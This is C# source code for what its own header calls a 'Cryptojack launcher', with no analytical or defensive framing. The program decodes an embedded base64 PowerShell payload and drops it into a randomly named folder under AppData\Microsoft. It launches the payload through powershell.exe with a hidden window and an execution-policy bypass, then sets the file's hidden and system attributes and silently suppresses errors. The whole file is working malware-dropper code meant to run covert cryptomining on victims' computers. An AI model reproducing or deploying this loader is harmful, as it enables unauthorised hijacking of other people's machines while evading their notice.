// Cryptojack launcher - compiles to a single executable with csc.exe
// Reads the embedded base64 payload, drops a hidden copy, runs it hidden.
using System;
using System.IO;
using System.Text;
using System.Diagnostics;
using System.Reflection;

class Launcher
{
    const string B64 = "@@B64@@";
    static string Rand(int n)
    {
        var sb = new StringBuilder();
        var r = new Random();
        const string cs = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
        for (int i = 0; i < n; i++) sb.Append(cs[r.Next(cs.Length)]);
        return sb.ToString();
    }

    static void Main(string[] args)
    {
        try
        {
            string payload = Encoding.UTF8.GetString(Convert.FromBase64String(B64));
            string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                                      "Microsoft", Rand(10));
            Directory.CreateDirectory(dir);
            string ps1 = Path.Combine(dir, Rand(7) + ".ps1");
            File.WriteAllText(ps1, payload, Encoding.UTF8);
            string ps = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Windows),
                                     "System32\\WindowsPowerShell\\v1.0\\powershell.exe");
            var psi = new ProcessStartInfo(ps);
            psi.Arguments = "-w hidden -nop -ep bypass -f \"" + ps1 + "\" -Mode install";
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.WindowStyle = ProcessWindowStyle.Hidden;
            Process.Start(psi);
            // hide our own file
            try { File.SetAttributes(ps1, FileAttributes.Hidden | FileAttributes.System); } catch {}
        }
        catch {}
        Environment.Exit(0);
    }
}
